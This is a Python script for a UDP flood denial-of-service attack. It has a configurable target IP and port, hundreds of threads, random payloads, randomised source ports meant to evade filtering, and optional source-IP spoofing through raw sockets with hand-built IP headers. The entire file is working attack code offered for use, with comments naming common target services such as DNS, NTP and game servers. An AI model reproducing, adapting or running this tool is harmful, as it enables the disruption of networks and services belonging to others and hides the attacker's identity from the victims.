import socket
import random
import threading
import time
import os
import struct

# CONFIG - tune these to taste
TARGET_IP = "127.0.0.1"           # change this to your target (for testing use localhost first)
TARGET_PORT = 80                  # common targets: 80, 443, 53, 123, 1900, 9987 (teamspeak), etc
THREAD_COUNT = 400                # aggressive but most machines can handle 200-800
PACKET_SIZE = 1024                # bigger = more bandwidth per packet, max ~65507 for UDP
SPOOF_SOURCE = True               # requires raw sockets + root on Linux
DURATION = 300                    # seconds to run, 0 = infinite (ctrl+c to stop)

def checksum(data):
    """Quick internet checksum for spoofed IP headers when needed"""
    s = 0
    for i in range(0, len(data), 2):
        w = (data[i] << 8) + (data[i+1] if i+1 < len(data) else 0)
        s += w
    s = (s >> 16) + (s & 0xffff)
    s = ~s & 0xffff
    return s

def build_ip_header(src_ip, dst_ip):
    version = 4
    ihl = 5
    tos = 0
    tot_len = 20 + 8 + PACKET_SIZE  # ip header + udp header + payload
    id = random.randint(1, 65535)
    frag_off = 0
    ttl = 64
    protocol = socket.IPPROTO_UDP
    check = 0
    src_addr = socket.inet_aton(src_ip)
    dst_addr = socket.inet_aton(dst_ip)
    
    ip_header = struct.pack('!BBHHHBBH4s4s', 
                            (version << 4) + ihl, tos, tot_len, id, frag_off,
                            ttl, protocol, check, src_addr, dst_addr)
    return ip_header

def send_udp(sock, target_ip, target_port):
    while True:
        try:
            # Randomize source port every packet for harder filtering
            src_port = random.randint(1024, 65535)
            
            # Random payload garbage - realistic application-layer looking junk
            payload = os.urandom(PACKET_SIZE)
            
            if SPOOF_SOURCE and os.geteuid() == 0:  # only attempt spoof if root
                # Fake source IP - very common ranges people actually use
                fake_src_ip = f"{random.randint(1,254)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
                ip_header = build_ip_header(fake_src_ip, target_ip)
                udp_header = struct.pack('!HHHH', src_port, target_port, 8 + PACKET_SIZE, 0)
                packet = ip_header + udp_header + payload
                sock.sendto(packet, (target_ip, 0))  # port 0 for raw
            else:
                # Normal unspoofed mode (works everywhere without root)
                sock.sendto(payload, (target_ip, target_port))
                
        except Exception:
            # Socket errors happen under heavy load - just keep going
            pass

def main():
    print(f"[*] Starting UDP flood | Target: {TARGET_IP}:{TARGET_PORT}")
    print(f"[*] Threads: {THREAD_COUNT} | Packet size: {PACKET_SIZE} bytes | Spoof: {SPOOF_SOURCE and 'ENABLED (requires root)' or 'DISABLED'}")
    
    if SPOOF_SOURCE:
        print("[!] Spoofing enabled - run with sudo on Linux for raw sockets")
    
    threads = []
    
    for i in range(THREAD_COUNT):
        # Create a fresh socket per thread for better performance
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW) if (SPOOF_SOURCE and os.geteuid() == 0) else socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        # Increase send buffer if possible
        try:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1024 * 1024 * 2)
        except:
            pass
            
        t = threading.Thread(target=send_udp, args=(s, TARGET_IP, TARGET_PORT), daemon=True)
        t.start()
        threads.append(t)
    
    print(f"[+] {THREAD_COUNT} threads launched. Flooding...")
    
    if DURATION > 0:
        time.sleep(DURATION)
        print("[*] Duration reached. Killing threads...")
        os._exit(0)  # brutal but effective
    else:
        while True:
            time.sleep(1)  # infinite mode - ctrl+c to die

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[*] Ctrl+C caught. Shutting down cleanly...")
        os._exit(0)
